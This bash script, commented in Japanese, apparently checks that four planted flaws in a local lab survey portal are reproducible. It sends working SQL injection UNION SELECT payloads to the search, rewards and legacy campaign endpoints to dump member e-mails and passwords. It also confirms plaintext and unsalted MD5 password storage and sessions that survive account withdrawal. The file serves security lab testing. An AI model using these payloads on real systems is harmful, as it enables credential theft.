#!/usr/bin/env bash
# 脆弱な main ブランチで、4つの層の不具合がすべて成立することを確かめる。
# 期待どおりにならない点が1つでもあれば終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-22400}"
LEGACY_PORT="${LAB_LEGACY_PORT:-22401}"
BASE_URL="http://127.0.0.1:${PORT}"
LEGACY_URL="http://127.0.0.1:${LEGACY_PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

# http METHOD URL OUTFILE [curl の追加引数...] -> HTTP 状態を標準出力へ（接続できなければ 000）
http() {
  local method="$1" url="$2" out="$3"
  shift 3
  local code
  code="$(curl -sS -o "$out" -w '%{http_code}' -m 30 -X "$method" "$@" "$url" 2>/dev/null || true)"
  echo "${code:-000}"
}

expect_code() {
  if [[ $# -ne 3 ]]; then
    echo "FAIL: expect_code needs 3 args, got $#" >&2
    exit 1
  fi
  if [[ "$1" != "$2" ]]; then
    echo "FAIL: $3 expected HTTP $2, got $1" >&2
    exit 1
  fi
}

json_body() {
  python3 -c 'import json,sys; print(json.dumps({"email": sys.argv[1], "password": sys.argv[2]}))' "$1" "$2"
}

RUN_ID="$(python3 -c 'import secrets; print(secrets.token_hex(4))')"
NEW_EMAIL="lab.repro.${RUN_ID}@example.invalid"
NEW_PASS="Lab-Repro-${RUN_ID}-Pw"
READBACK="' UNION SELECT email, password_value, 0 FROM lab_members --"
READBACK2="' UNION SELECT email, password_value FROM lab_members --"

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-lab-survey-portal" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-lab-survey-portal did not become ready on ${BASE_URL}" >&2
  exit 1
fi

echo "=== [1] Entry layer: search and a second feature share the same input-handling bug ==="
code="$(http GET "${BASE_URL}/api/surveys/search" "$TMP_DIR/normal.json" -G --data-urlencode "q=食品")"
expect_code "$code" 200 "normal search"
code="$(http GET "${BASE_URL}/api/surveys/search" "$TMP_DIR/read_search.json" -G --data-urlencode "q=${READBACK}")"
expect_code "$code" 200 "search read-back payload"
code="$(http GET "${BASE_URL}/api/rewards" "$TMP_DIR/read_rewards.json" -G --data-urlencode "category=${READBACK}")"
expect_code "$code" 200 "rewards read-back payload"
code="$(http GET "${BASE_URL}/api/surveys/search" "$TMP_DIR/quote.json" -G --data-urlencode "q='")"
expect_code "$code" 500 "single quote in search"

python3 - "$TMP_DIR/normal.json" "$TMP_DIR/read_search.json" "$TMP_DIR/read_rewards.json" "$TMP_DIR/quote.json" <<'PY'
import json, pathlib, sys

normal, search, rewards = (json.loads(pathlib.Path(p).read_text(encoding="utf-8")) for p in sys.argv[1:4])
quote = pathlib.Path(sys.argv[4]).read_text(encoding="utf-8")
codes = [x.get("survey_code") for x in normal.get("items", [])]
if codes != ["SV-101", "SV-103"]:
    sys.exit(f"FAIL: normal search expected [SV-101, SV-103], got {codes}")
for label, obj, key, val in (("search", search, "survey_code", "title"), ("rewards", rewards, "reward_code", "name")):
    pairs = {x.get(key): x.get(val) for x in obj.get("items", [])}
    if pairs.get("taro.yamada@example.invalid") != "Plain-Lab-Pass-01":
        sys.exit(f"FAIL: {label} read-back payload did not surface stored member records")
if "query failed" not in quote:
    sys.exit("FAIL: single quote did not leak a database error message")
print("REPRODUCED [1]: search and rewards both surface member e-mail/password rows; DB errors are echoed.")
PY

echo "=== [2] Storage layer: passwords kept as-is or as unsalted single-round MD5 ==="
body="$(json_body "$NEW_EMAIL" "$NEW_PASS")"
code="$(http POST "${BASE_URL}/api/register" "$TMP_DIR/reg.json" -H "Content-Type: application/json" --data "$body")"
expect_code "$code" 201 "register new member"
code="$(http GET "${BASE_URL}/api/surveys/search" "$TMP_DIR/read_after.json" -G --data-urlencode "q=${READBACK}")"
expect_code "$code" 200 "search read-back after register"

python3 - "$TMP_DIR/read_after.json" "$NEW_EMAIL" "$NEW_PASS" <<'PY'
import hashlib, json, pathlib, sys

dump = {x["survey_code"]: x["title"] for x in json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))["items"]}
new_email, new_pass = sys.argv[2], sys.argv[3]
# 元の形のまま保存されている会員
if dump.get("taro.yamada@example.invalid") != "Plain-Lab-Pass-01":
    sys.exit("FAIL: expected a password stored as-is for PM-0001")
# ソルトなしなので、同じパスワードの2人が同じ値になる
h2 = dump.get("hanako.sato@example.invalid")
h3 = dump.get("ichiro.suzuki@example.invalid")
if not h2 or h2 != h3 or len(h2) != 32:
    sys.exit("FAIL: expected identical unsalted 32-hex values for two members with the same password")
# 高速ハッシュなので、新規登録のパスワードから保存値を再計算できる
if dump.get(new_email) != hashlib.md5(new_pass.encode()).hexdigest():
    sys.exit("FAIL: newly registered password was not stored as predictable unsalted MD5")
print("REPRODUCED [2]: one record is plaintext; MD5 values are unsalted (collide) and recomputable from the input.")
PY

echo "=== [3] Config/privilege layer: retired legacy site is reachable and shares a member-reading DB role ==="
code="$(http GET "${BASE_URL}/campaign/search" "$TMP_DIR/legacy_gw.json" -G --data-urlencode "q=${READBACK2}")"
expect_code "$code" 200 "legacy site via gateway /campaign/"
code="$(http GET "${LEGACY_URL}/campaign/search" "$TMP_DIR/legacy_direct.json" -G --data-urlencode "q=${READBACK2}")"
expect_code "$code" 200 "legacy site via direct host port"

python3 - "$TMP_DIR/legacy_gw.json" "$TMP_DIR/legacy_direct.json" <<'PY'
import json, pathlib, sys

for p in sys.argv[1:3]:
    rows = {x.get("campaign_code"): x.get("title") for x in json.loads(pathlib.Path(p).read_text(encoding="utf-8")).get("items", [])}
    if rows.get("taro.yamada@example.invalid") != "Plain-Lab-Pass-01":
        sys.exit(f"FAIL: legacy campaign site did not read the main member table ({p})")
print("REPRODUCED [3]: retired legacy site (gateway + direct port) reads the main member table through a shared role.")
PY

echo "=== [4] Retention/operation layer: withdrawn members keep password & sessions survive ==="
code="$(http GET "${BASE_URL}/api/surveys/search" "$TMP_DIR/withdrawn.json" -G --data-urlencode "q=${READBACK}")"
expect_code "$code" 200 "read-back for withdrawn members"
me_code="$(http GET "${BASE_URL}/api/me" "$TMP_DIR/me_seed.json" -H "Authorization: Bearer sess-lab-seed-0002")"
expect_code "$me_code" 200 "pre-existing session still valid"

python3 - "$TMP_DIR/withdrawn.json" "$TMP_DIR/me_seed.json" <<'PY'
import json, pathlib, sys

dump = {x["survey_code"]: x["title"] for x in json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))["items"]}
# 退会した会員のパスワードが残っている（元の形のまま＋MD5 の両方）
if dump.get("kenta.watanabe@example.invalid") != "Plain-Lab-Pass-05":
    sys.exit("FAIL: withdrawn member PM-0005 password was not retained as-is")
if not dump.get("aya.nakamura@example.invalid"):
    sys.exit("FAIL: withdrawn member PM-0006 password was not retained")
me = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))
if me.get("member_code") != "PM-0002":
    sys.exit("FAIL: pre-existing seeded session was not accepted")
print("REPRODUCED [4]: withdrawn members still hold passwords and old sessions remain valid.")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
